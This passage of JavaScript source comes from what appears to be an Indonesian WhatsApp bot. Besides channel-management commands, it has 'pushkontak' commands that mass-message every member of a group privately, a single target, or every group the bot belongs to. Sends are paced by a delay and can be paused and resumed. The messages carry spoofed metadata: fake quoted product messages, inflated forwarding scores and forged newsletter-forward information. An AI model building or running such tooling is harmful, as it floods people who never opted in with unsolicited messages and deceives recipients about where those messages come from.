            dchChannels = newsletters.map(n => ({
              id: n.id || n.thread_metadata?.id || '',
              name: n.name || n.thread_metadata?.name?.text || 'Unknown'
            })).filter(n => n.id)
          } catch {}

          if (dchChannels.length === 0) {
            return reply(sock, jid, `\`[❌] Tidak ada channel yang difollow bot\``, msg)
          }

          let dchBody = `*🗑️ ʜᴀᴘᴜꜱ ᴄʜᴀɴɴᴇʟ*\n\n`
          dchBody += `*ᴄᴀʀᴀ:* \`${prefix}admdch <JID/link>\`\n\n`
          dchBody += `*ᴄʜᴀɴɴᴇʟ ʏᴀɴɢ ᴅɪꜰᴏʟʟᴏᴡ:*\n\n`
          dchChannels.forEach((ch, i) => {
            dchBody += `*${i + 1}. ${ch.name}*\n\`${ch.id}\`\n\n`
          })
          return reply(sock, jid, dchBody.trim(), msg)
        }

        // Parse input
        let dchJid = dchRaw
        const dchLinkMatch = dchRaw.match(/whatsapp\.com\/channel\/([A-Za-z0-9_-]+)/)
        if (dchLinkMatch) {
          try {
            const meta = await sock.newsletterMetadata('invite', dchLinkMatch[1])
            if (!meta?.id) throw new Error('Channel tidak ditemukan')
            dchJid = meta.id
          } catch (e) {
            return reply(sock, jid, `\`[❌] Gagal resolve link: ${e.message}\``, msg)
          }
        } else if (!dchRaw.includes('@newsletter')) {
          dchJid = `${dchRaw}@newsletter`
        }

        let dchName = dchJid
        try {
          const meta = await sock.newsletterMetadata('jid', dchJid)
          dchName = meta?.name || meta?.thread_metadata?.name?.text || dchJid
        } catch {}

        try {
          await sock.newsletterUnfollow(dchJid)
          const dchBtn = new Button(sock)
          dchBtn.setTitle('🗑️ 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 𝗗𝗜𝗛𝗔𝗣𝗨𝗦')
          dchBtn.setBody(
            `*🗑️ ʙᴇʀʜᴀꜱɪʟ ᴜɴꜰᴏʟʟᴏᴡ ᴄʜᴀɴɴᴇʟ*\n\n` +
            `*ɴᴀᴍᴀ:* ${dchName}\n` +
            `*ᴊɪᴅ:* \`${dchJid}\`\n\n` +
            `ᴄʜᴀɴɴᴇʟ ꜱᴜᴅᴀʜ ᴅɪʜᴀᴘᴜꜱ ᴅᴀʀɪ ᴅᴀꜰᴛᴀʀ ʙᴏᴛ.`
          )
          dchBtn.setFooter('✦ ᴇʟʏɴɴ ᴄʜᴀɴɴᴇʟ')
          dchBtn.addReply('📡 𝗟𝗶𝘀𝘁 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}listch`)
          dchBtn.addReply('➕ 𝗧𝗮𝗺𝗯𝗮𝗵 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}addch`)
          await dchBtn.send(jid, { quoted: msg })
        } catch (e) {
          return reply(sock, jid, `\`[❌] Gagal unfollow channel: ${e.message}\``, msg)
        }

        await reactDone()
        break
      }

      // ── listch: alias listchannel, tampil semua channel yang difollow bot ──

      //---------------------[ LISTCH ] -----------------------\\

      case 'listch': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        let listchChannels = []
        try {
          const subscribed = await sock.newsletterSubscribed()
          const newsletters = Array.isArray(subscribed) ? subscribed : (subscribed?.newsletters || subscribed?.result || [])
          listchChannels = newsletters.map(n => ({
            id: n.id || n.thread_metadata?.id || '',
            name: n.name || n.thread_metadata?.name?.text || 'Unknown',
            subscribers: n.subscribers_count || n.thread_metadata?.subscribers_count || null,
            verification: n.verification || n.thread_metadata?.verification || null
          })).filter(n => n.id)
        } catch {}

        if (listchChannels.length === 0) {
          const noChBtn = new Button(sock)
          noChBtn.setTitle('📡 𝗕𝗘𝗟𝗨𝗠 𝗔𝗗𝗔 𝗖𝗛𝗔𝗡𝗡𝗘𝗟')
          noChBtn.setBody(
            `*📡 ᴅᴀꜰᴛᴀʀ ᴄʜᴀɴɴᴇʟ ᴋᴏꜱᴏɴɢ*\n\n` +
            `ʙᴏᴛ ʙᴇʟᴜᴍ ꜰᴏʟʟᴏᴡ ᴄʜᴀɴɴᴇʟ ᴀᴘᴀᴘᴜɴ.\n\n` +
            `ᴛᴀᴍʙᴀʜᴋᴀɴ ᴄʜᴀɴɴᴇʟ ᴅᴇɴɢᴀɴ:\n\`${prefix}addch <JID/link>\``
          )
          noChBtn.setFooter('✦ ᴇʟʏɴɴ ᴄʜᴀɴɴᴇʟ')
          noChBtn.addReply('➕ 𝗧𝗮𝗺𝗯𝗮𝗵 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}addch`)
          await noChBtn.send(jid, { quoted: msg })
          break
        }

        const listchBtn = new Button(sock)
        listchBtn.setTitle(`📡 𝗟𝗜𝗦𝗧 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 (${listchChannels.length})`)
        let listchBody = `*📡 ᴅᴀꜰᴛᴀʀ ᴄʜᴀɴɴᴇʟ ʏᴀɴɢ ᴅɪꜰᴏʟʟᴏᴡ ʙᴏᴛ*\n\n`
        listchChannels.forEach((ch, i) => {
          const badge = ch.verification === 'VERIFIED' ? ' ✓' : ''
          const subs = ch.subscribers ? ` • ${ch.subscribers} subscriber` : ''
          listchBody += `*${i + 1}. ${ch.name}${badge}*${subs}\n\`${ch.id}\`\n\n`
        })
        listchBody += `*ᴋɪʀɪᴍ ᴘᴇꜱᴀɴ:* \`${prefix}jpmch <pesan>\`\n`
        listchBody += `*ʜᴀᴘᴜꜱ ᴄʜᴀɴɴᴇʟ:* \`${prefix}admdch <JID>\``
        listchBtn.setBody(listchBody.trim())
        listchBtn.setFooter(`✦ ᴛᴏᴛᴀʟ: ${listchChannels.length} ᴄʜᴀɴɴᴇʟ`)
        listchBtn.addReply('➕ 𝗧𝗮𝗺𝗯𝗮𝗵 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}addch`)
        listchBtn.addReply('📣 𝗞𝗶𝗿𝗶𝗺 𝗸𝗲 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}jpmch`)
        await listchBtn.send(jid, { quoted: msg })

        await reactDone()
        break
      }

      //---------------------[ PUSHKONTAKMENU ] -----------------------\\

      case 'pushkontakmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listPush}`)
        break

      //---------------------[ PUSHKONTAK ] -----------------------\\

      case 'pushkontak': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (!isGroup(jid)) {
          return reply(sock, jid, `> ❌ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ʜᴀʀᴜꜱ ᴅɪᴘᴀᴋᴀɪ ᴅɪ ᴅᴀʟᴀᴍ ɢʀᴜᴘ.\n> ⬡ ᴘᴇꜱᴀɴ ᴀᴋᴀɴ ᴅɪᴄʜᴀᴛ-ᴘʀɪʙᴀᴅɪ ᴋᴇ ꜱᴇᴛɪᴀᴘ ᴍᴇᴍʙᴇʀ ɢʀᴜᴘ ɪɴɪ.`, msg)
        }
        if (globalThis._pushRunning) return reply(sock, jid, '> ⬣ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ! ᴋᴇᴛɪᴋ `' + prefix + 'ᴊᴇᴅᴀᴘᴜꜱʜ` ᴜɴᴛᴜᴋ ʜᴇɴᴛɪᴋᴀɴ.', msg)

        const pk1Quoted = Object.values(msg.message || {}).map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
        const pk1Text = text?.trim() || null

        if (!pk1Text && !pk1Quoted) {
          const pk1FakeQuoted = {
            key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_PUSHKONTAK', participant: '0@s.whatsapp.net' },
            message: {
              productMessage: {
                product: {
                  productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                  title: '乂 𝗘𝗟𝗬𝗡𝗡 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞 乂',
                  description: '𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗸𝗲 𝗠𝗲𝗺𝗯𝗲𝗿 𝗚𝗿𝘂𝗽',
                  currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
              }
            }
          }

          let pk1Body = `乂  *ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ - ᴍᴇᴍʙᴇʀ ɢʀᴜᴘ*\n\n`
          pk1Body += `┌  ✦  *ᴄᴀʀᴀ ᴘᴀᴋᴀɪ*\n`
          pk1Body += `│  ◦ ᴋɪʀɪᴍ ᴛᴇᴋꜱ: \`${prefix}pushkontak <pesan>\`\n`
          pk1Body += `│  ◦ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ: ʀᴇᴘʟʏ ʟᴀʟᴜ ᴋᴇᴛɪᴋ \`${prefix}pushkontak\`\n`
          pk1Body += `├  ✦  *ᴅᴇᴛᴀɪʟ*\n`
          pk1Body += `│  ◦ ᴛᴀʀɢᴇᴛ: ꜱᴇᴛɪᴀᴘ ᴍᴇᴍʙᴇʀ ᴅɪ ɢʀᴜᴘ ɪɴɪ (ᴅᴍ ᴘʀɪʙᴀᴅɪ)\n`
          pk1Body += `│  ◦ ᴅᴇʟᴀʏ ꜱᴀᴀᴛ ɪɴɪ: \`${globalThis._pushDelay || 3000}ms\`\n`
          pk1Body += `└  ◦ ꜱᴛᴏᴘ: \`${prefix}jedapush\`\n\n`
          pk1Body += `ᴋʟɪᴋ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴘᴇɴɢᴀᴛᴜʀᴀɴ ᴄᴇᴘᴀᴛ.`

          const pk1Hint = new Button(sock)
          pk1Hint.setBody(pk1Body)
          pk1Hint.setFooter('ᴇʟʏɴɴ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ')
          pk1Hint.setContextInfo({ isForwarded: true, forwardingScore: 9999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } })
          pk1Hint.setParams({ bottom_sheet: { in_thread_buttons_limit: 2, divider_indices: [1, 2, 999], list_title: '乂 𝗣𝗜𝗟𝗜𝗛𝗔𝗡 𝗠𝗘𝗡𝗨', button_title: '乂 𝗟𝗜𝗛𝗔𝗧 𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜' } })
          pk1Hint.addSelection('乂 𝗣𝗘𝗡𝗚𝗔𝗧𝗨𝗥𝗔𝗡 𝗖𝗘𝗣𝗔𝗧')
          pk1Hint.makeSection('⚙️ 𝗨𝗧𝗜𝗟𝗜𝗧𝗔𝗦 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞', '𝗙𝗜𝗧𝗨𝗥')
          pk1Hint.makeRow('𝗔𝗸𝘀𝗶 𝗖𝗲𝗽𝗮𝘁', '⏱️ 𝗔𝘁𝘂𝗿 𝗗𝗲𝗹𝗮𝘆', '𝗨𝗯𝗮𝗵 𝗷𝗮𝗿𝗮𝗸 𝘄𝗮𝗸𝘁𝘂 𝗮𝗻𝘁𝗮𝗿 𝗸𝗶𝗿𝗶𝗺', `${prefix}setdelaypush`)
          pk1Hint.makeRow('𝗔𝗸𝘀𝗶 𝗖𝗲𝗽𝗮𝘁', '📜 𝗠𝗲𝗻𝘂 𝗣𝘂𝘀𝗵', '𝗟𝗶𝗵𝗮𝘁 𝘀𝗲𝗺𝘂𝗮 𝗰𝗼𝗺𝗺𝗮𝗻𝗱 𝗽𝘂𝘀𝗵𝗸𝗼𝗻𝘁𝗮𝗸', `${prefix}pushkontakmenu`)
          await pk1Hint.send(jid, { quoted: pk1FakeQuoted })
          break
        }

        let pk1Members = []
        try {
          const groupMetaPk1 = await sock.groupMetadata(jid)
          pk1Members = groupMetaPk1.participants.map(p => p.id).filter(p => p !== sock.user.id?.split(':')[0] + '@s.whatsapp.net')
        } catch { return reply(sock, jid, '> ❌ ɢᴀɢᴀʟ ᴀᴍʙɪʟ ᴅᴀᴛᴀ ᴍᴇᴍʙᴇʀ ɢʀᴜᴘ.', msg) }

        const pk1Delay = globalThis._pushDelay || 3000

        globalThis._pushPausedTargets = pk1Members
        globalThis._pushPausedText    = pk1Text
        globalThis._pushPausedQuoted  = pk1Quoted
        globalThis._pushPausedType    = 'pushkontak'
        globalThis._pushPausedSent    = 0
        globalThis._pushPausedTotal   = pk1Members.length
        globalThis._pushRunning = true

        const pk1ProgMsg = await sock.sendMessage(jid, {
          text: `\`[🎯] ꜱᴛᴀʀᴛ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ — ${pk1Members.length} ᴍᴇᴍʙᴇʀ | ᴅᴇʟᴀʏ: ${pk1Delay}ms\``
        }, { quoted: msg })

        let pk1Sent = 0, pk1Failed = 0
        for (let _pi = 0; _pi < pk1Members.length; _pi++) {
          const pk1Target = pk1Members[_pi]
          if (!globalThis._pushRunning) {
            globalThis._pushPausedTargets = pk1Members.slice(_pi)
            globalThis._pushPausedSent    = pk1Sent
            break
          }
          try {
            if (pk1Quoted) {
              const pk1MsgType = Object.keys(pk1Quoted).find(k => k !== 'messageContextInfo')
              if (pk1MsgType) await sock.sendMessage(pk1Target, { forward: { key: { remoteJid: jid, id: 'quoted' }, message: pk1Quoted } })
            } else {
              await sock.sendMessage(pk1Target, {
                text: pk1Text,
                contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
              })
            }
            pk1Sent++
          } catch { pk1Failed++ }

          if (pk1Sent % 5 === 0) {
            await sock.sendMessage(jid, { text: `\`[🎯] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ: ${pk1Sent}/${pk1Members.length} | ❌ ${pk1Failed}\``, edit: pk1ProgMsg.key })
          }
          await new Promise(r => setTimeout(r, pk1Delay))
        }

        globalThis._pushRunning = false
        if (globalThis._pushPausedTargets?.length > 0 && pk1Sent < pk1Members.length) {
          await sock.sendMessage(jid, {
            text: `\`[⏸️] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ᴅɪᴊᴇᴅᴀ — ${pk1Sent} ᴛᴇʀᴋɪʀɪᴍ | ꜱɪꜱᴀ: ${pk1Members.length - pk1Sent} | ᴋᴇᴛɪᴋ ${prefix}startpush ᴜɴᴛᴜᴋ ʟᴀɴᴊᴜᴛ\``,
            edit: pk1ProgMsg.key
          })
        } else {
          globalThis._pushPausedTargets = []
          await sock.sendMessage(jid, {
            text: `\`[✅] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱᴇʟᴇꜱᴀɪ — ${pk1Sent} ʙᴇʀʜᴀꜱɪʟ | ❌ ${pk1Failed} ɢᴀɢᴀʟ\``,
            edit: pk1ProgMsg.key
          })
        }
        await reactDone()
        break
      }

      //---------------------[ PUSHKONTAK2 ] -----------------------\\

      case 'pushkontak2': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const pk2Raw = text?.trim() || ''
        const pk2QuotedMsg = Object.values(msg.message || {}).map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null

        const pk2Bar = pk2Raw.indexOf('|')
        let pk2TargetRaw = pk2Bar !== -1 ? pk2Raw.slice(0, pk2Bar).trim() : pk2Raw.trim()
        let pk2Body = pk2Bar !== -1 ? pk2Raw.slice(pk2Bar + 1).trim() : null

        if (!pk2TargetRaw) {
          const pk2HintFakeQuoted = {
            key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_PUSHKONTAK2', participant: '0@s.whatsapp.net' },
            message: {
              productMessage: {
                product: {
                  productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                  title: '乂 𝗘𝗟𝗬𝗡𝗡 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞𝟮 乂',
                  description: '𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗸𝗲 𝟭 𝗧𝗮𝗿𝗴𝗲𝘁 𝗦𝗽𝗲𝘀𝗶𝗳𝗶𝗸',
                  currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
              }
            }
          }

          let pk2HintBody = `乂  *ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ2 - ᴘʀɪᴠᴀᴛᴇ*\n\n`
          pk2HintBody += `┌  ✦  *ᴄᴀʀᴀ ᴘᴀᴋᴀɪ*\n`
          pk2HintBody += `│  ◦ ꜰᴏʀᴍᴀᴛ: \`${prefix}pushkontak2 target|teks\`\n`
          pk2HintBody += `│  ◦ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ: ʀᴇᴘʟʏ ʟᴀʟᴜ \`${prefix}pushkontak2 target\`\n`
          pk2HintBody += `├  ✦  *ᴄᴏɴᴛᴏʜ*\n`
          pk2HintBody += `│  ◦ \`${prefix}pushkontak2 628123456789|Halo kak!\`\n`
          pk2HintBody += `└  ◦ ᴛᴀʀɢᴇᴛ ʙɪꜱᴀ ɴᴏᴍᴏʀ ʜᴘ, ᴍᴇɴᴛɪᴏɴ, ᴀᴛᴀᴜ ᴊɪᴅ ʟᴇɴɢᴋᴀᴘ\n\n`
          pk2HintBody += `ᴋʟɪᴋ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇᴍʙᴜᴋᴀ ᴅᴀꜰᴛᴀʀ ᴋᴏɴᴛᴀᴋ.`

          const pk2Hint = new Button(sock)
          pk2Hint.setBody(pk2HintBody)
          pk2Hint.setFooter('ᴇʟʏɴɴ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ2')
          pk2Hint.setContextInfo({ isForwarded: true, forwardingScore: 9999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } })
          pk2Hint.addReply('📋 𝗟𝗶𝗵𝗮𝘁 𝗞𝗼𝗻𝘁𝗮𝗸', `${prefix}listkontak`)
          await pk2Hint.send(jid, { quoted: pk2HintFakeQuoted })
          break
        }

        if (!pk2Body && !pk2QuotedMsg) {
          return reply(sock, jid, `\`[❌] ᴛᴇᴋꜱ/ǫᴜᴏᴛᴇᴅ ᴋᴏꜱᴏɴɢ. ꜰᴏʀᴍᴀᴛ: ${prefix}pushkontak2 target|teks\``, msg)
        }

        let pk2Jid = pk2TargetRaw.replace(/[^0-9]/g, '')
        if (!pk2Jid) return reply(sock, jid, `\`[❌] ᴛᴀʀɢᴇᴛ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ.\``, msg)
        pk2Jid = pk2Jid + '@s.whatsapp.net'

        const pk2FakeId = Array.from({ length: 16 }, () =>
          '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ'[Math.floor(Math.random() * 36)]
        ).join('')

        const pk2QuotedObj = pk2QuotedMsg || {
          extendedTextMessage: {
            text: `✦ ${config.botName} — ᴘʀɪᴏʀɪᴛᴀꜱ ᴍᴇꜱꜱᴀɢᴇ`,
            contextInfo: { isForwarded: true, forwardingScore: 1 }
          }
        }

        try {
          const pk2Interactive = generateWAMessageFromContent(pk2Jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: {
                  body: { text: pk2Body || '\u200b' },
                  footer: { text: `✦ ${config.botName} — ᴘᴜꜱʜ ᴘʀɪᴠᴀᴛᴇ` },
                  contextInfo: {
                    quotedMessage: pk2QuotedObj,
                    stanzaId: pk2FakeId,
                    participant: pk2Jid,
                    remoteJid: pk2Jid,
                    isForwarded: true,
                    forwardingScore: 9999999,
                    forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 }
                  },
                  nativeFlowMessage: { buttons: [] }
                }
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })

          await sock.relayMessage(pk2Jid, pk2Interactive.message, { messageId: pk2Interactive.key.id })

          const pk2DoneFakeQuoted = {
            key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_PUSHKONTAK2_DONE', participant: '0@s.whatsapp.net' },
            message: {
              productMessage: {
                product: {
                  productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                  title: '乂 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞𝟮 𝗧𝗘𝗥𝗞𝗜𝗥𝗜𝗠 乂',
                  description: '𝗣𝗲𝘀𝗮𝗻 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗕𝗲𝗿𝗵𝗮𝘀𝗶𝗹 𝗗𝗶𝗸𝗶𝗿𝗶𝗺',
                  currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
              }
            }
          }

          let pk2DoneBody = `乂  *ʙᴇʀʜᴀꜱɪʟ ᴋɪʀɪᴍ ᴘʀɪᴠᴀᴛᴇ*\n\n`
          pk2DoneBody += `┌  ✦  *ᴅᴇᴛᴀɪʟ*\n`
          pk2DoneBody += `│  ◦ ᴛᴀʀɢᴇᴛ: \`${pk2Jid}\`\n`
          pk2DoneBody += `└  ◦ ɪꜱɪ: ${pk2Body ? pk2Body.slice(0, 80) : '(ꜰᴏʀᴡᴀʀᴅ ǫᴜᴏᴛᴇᴅ)'}`

          const pk2DoneBtn = new Button(sock)
          pk2DoneBtn.setBody(pk2DoneBody)
          pk2DoneBtn.setFooter('ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ2')
          await pk2DoneBtn.send(jid, { quoted: pk2DoneFakeQuoted })
        } catch (e) {
          return reply(sock, jid, `\`[❌] ɢᴀɢᴀʟ ᴋɪʀɪᴍ: ${e.message}\``, msg)
        }

        await reactDone()
        break
      }

      //---------------------[ PUSHKONTAK3 ] -----------------------\\

      case 'pushkontak3': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (globalThis._pushRunning) return reply(sock, jid, '> ⬣ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ! ᴋᴇᴛɪᴋ `' + prefix + 'ᴊᴇᴅᴀᴘᴜꜱʜ` ᴜɴᴛᴜᴋ ʜᴇɴᴛɪᴋᴀɴ.', msg)

        const pk3Quoted = Object.values(msg.message || {}).map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
        const pk3Text = text?.trim() || globalThis._pushDefaultText || null

        if (!pk3Text && !pk3Quoted) {
          const pk3FakeQuoted = {
            key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_PUSHKONTAK3', participant: '0@s.whatsapp.net' },
            message: {
              productMessage: {
                product: {
                  productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                  title: '乂 𝗘𝗟𝗬𝗡𝗡 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞𝟯 乂',
                  description: '𝗔𝘂𝘁𝗼 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗸𝗲 𝗦𝗲𝗺𝘂𝗮 𝗚𝗿𝘂𝗽',
                  currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
              }
            }
          }

          let pk3HintBody = `乂  *ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ3 - ᴀʟʟ ɢʀᴏᴜᴘ*\n\n`
          pk3HintBody += `┌  ✦  *ᴄᴀʀᴀ ᴘᴀᴋᴀɪ*\n`
          pk3HintBody += `│  ◦ ᴋɪʀɪᴍ ᴛᴇᴋꜱ: \`${prefix}pushkontak3 <pesan>\`\n`
          pk3HintBody += `│  ◦ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ: ʀᴇᴘʟʏ ʟᴀʟᴜ \`${prefix}pushkontak3\`\n`
          pk3HintBody += `├  ✦  *ᴅᴇᴛᴀɪʟ*\n`
          pk3HintBody += `│  ◦ ᴛᴀʀɢᴇᴛ: ᴏᴛᴏᴍᴀᴛɪꜱ ᴋᴇ ꜱᴇᴍᴜᴀ ɢʀᴜᴘ ʙᴏᴛ\n`
          pk3HintBody += `└  ◦ ᴅᴇʟᴀʏ: \`${globalThis._pushDelay || 3000}ms\`\n\n`
          pk3HintBody += `ᴋᴀʟᴀᴜ ᴛɪᴅᴀᴋ ɪꜱɪ ᴛᴇᴋꜱ, ᴀᴋᴀɴ ᴘᴀᴋᴀɪ ᴛᴇᴋꜱ ᴅᴇꜰᴀᴜʟᴛ ᴅᴀʀɪ \`${prefix}settextpush\``

          const pk3Hint = new Button(sock)
          pk3Hint.setBody(pk3HintBody)
          pk3Hint.setFooter('ᴇʟʏɴɴ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ3')
          pk3Hint.setContextInfo({ isForwarded: true, forwardingScore: 9999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } })
          pk3Hint.setParams({ bottom_sheet: { in_thread_buttons_limit: 2, divider_indices: [1, 2, 999], list_title: '乂 𝗣𝗜𝗟𝗜𝗛𝗔𝗡 𝗠𝗘𝗡𝗨', button_title: '乂 𝗟𝗜𝗛𝗔𝗧 𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜' } })
          pk3Hint.addSelection('乂 𝗣𝗘𝗡𝗚𝗔𝗧𝗨𝗥𝗔𝗡 𝗖𝗘𝗣𝗔𝗧')
          pk3Hint.makeSection('⚙️ 𝗨𝗧𝗜𝗟𝗜𝗧𝗔𝗦 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞𝟯', '𝗙𝗜𝗧𝗨𝗥')
          pk3Hint.makeRow('𝗔𝗸𝘀𝗶 𝗖𝗲𝗽𝗮𝘁', '📂 𝗟𝗶𝗵𝗮𝘁 𝗚𝗿𝘂𝗽', '𝗖𝗲𝗸 𝗱𝗮𝗳𝘁𝗮𝗿 𝗴𝗿𝘂𝗽 𝗯𝗼𝘁', `${prefix}listgc`)
          pk3Hint.makeRow('𝗔𝗸𝘀𝗶 𝗖𝗲𝗽𝗮𝘁', '📝 𝗦𝗲𝘁 𝗗𝗲𝗳𝗮𝘂𝗹𝘁 𝗧𝗲𝗸𝘀', '𝗔𝘁𝘂𝗿 𝘁𝗲𝗸𝘀 𝗯𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗱𝗲𝗳𝗮𝘂𝗹𝘁', `${prefix}settextpush`)
          await pk3Hint.send(jid, { quoted: pk3FakeQuoted })
          break
        }

        let pk3Groups = []
        try {
          const pk3Chats = await sock.groupFetchAllParticipating()
          for (const [pk3GcJid, pk3Meta] of Object.entries(pk3Chats)) {
            pk3Groups.push({ jid: pk3GcJid, name: pk3Meta.subject || 'NoName', count: pk3Meta.participants?.length || 0 })
          }
        } catch { return reply(sock, jid, '> ❌ ɢᴀɢᴀʟ ᴀᴍʙɪʟ ᴅᴀᴛᴀ ɢʀᴜᴘ.', msg) }

        if (pk3Groups.length === 0) return reply(sock, jid, '> ⬣ ʙᴏᴛ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴅɪ ɢʀᴜᴘ ᴍᴀɴᴀᴘᴜɴ.', msg)

        const pk3Delay = globalThis._pushDelay || 3000
        const pk3TotalMembers = pk3Groups.reduce((a, g) => a + g.count, 0)

        globalThis._pushPausedTargets = pk3Groups
        globalThis._pushPausedText    = pk3Text
        globalThis._pushPausedQuoted  = pk3Quoted
        globalThis._pushPausedType    = 'pushkontak3'
        globalThis._pushPausedSent    = 0
        globalThis._pushPausedTotal   = pk3Groups.length
        globalThis._pushRunning = true

        const pk3ProgMsg = await sock.sendMessage(jid, {
          text: `\`[🌐] ꜱᴛᴀʀᴛ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ3 — ${pk3Groups.length} ɢʀᴜᴘ (~${pk3TotalMembers} ᴍᴇᴍʙᴇʀ) | ᴅᴇʟᴀʏ: ${pk3Delay}ms\``
        }, { quoted: msg })

        let pk3Sent = 0, pk3Failed = 0
        for (let _p3 = 0; _p3 < pk3Groups.length; _p3++) {
          const pk3G = pk3Groups[_p3]
          if (!globalThis._pushRunning) {
            globalThis._pushPausedTargets = pk3Groups.slice(_p3)
            globalThis._pushPausedSent    = pk3Sent
            break
          }
          try {
            if (pk3Quoted) {
              const pk3MsgType = Object.keys(pk3Quoted).find(k => k !== 'messageContextInfo')
              if (pk3MsgType) await sock.sendMessage(pk3G.jid, { forward: { key: { remoteJid: jid, id: 'quoted' }, message: pk3Quoted } })
            } else {
              await sock.sendMessage(pk3G.jid, {
                text: pk3Text,
                contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
              })
            }
            pk3Sent++
          } catch { pk3Failed++ }

          if (pk3Sent % 5 === 0) {
            await sock.sendMessage(jid, { text: `\`[🌐] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ3: ${pk3Sent}/${pk3Groups.length} ɢʀᴜᴘ | ❌ ${pk3Failed}\``, edit: pk3ProgMsg.key })
          }
          await new Promise(r => setTimeout(r, pk3Delay))
        }

        globalThis._pushRunning = false
        if (globalThis._pushPausedTargets?.length > 0 && pk3Sent < pk3Groups.length) {
          await sock.sendMessage(jid, {
